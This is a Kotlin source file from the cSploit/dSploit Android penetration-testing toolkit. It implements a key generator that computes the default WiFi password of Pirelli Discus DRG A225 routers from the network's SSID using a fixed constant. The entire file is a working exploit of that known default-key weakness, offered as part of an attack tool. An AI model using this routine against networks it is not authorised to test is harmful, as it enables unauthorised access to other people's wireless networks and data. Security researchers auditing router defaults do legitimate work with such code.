/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.wifi.algorithms

import org.csploit.android.wifi.Keygen

/**
 * The algortihm is described on the pdf below
 * Link:http://www.remote-exploit.org/content/Pirelli_Discus_DRG_A225_WiFi_router.pdf
 *
 * @author Rui Araújo
 */
class DiscusKeygen(ssid: String, mac: String, level: Int, enc: String) :
    Keygen(ssid, mac, level, enc) {

    override fun getKeys(): MutableList<String>? {
        val routerEssid: Int =
            Integer.parseInt(getSsidName().substring(getSsidName().length - 6), 16)
        val result: Int = (routerEssid - essidConst) shr 2
        addPassword("YW0" + Integer.toString(result))
        return getResults()
    }

    companion object {
        private const val essidConst: Int = 0xD0EC31
    }
}
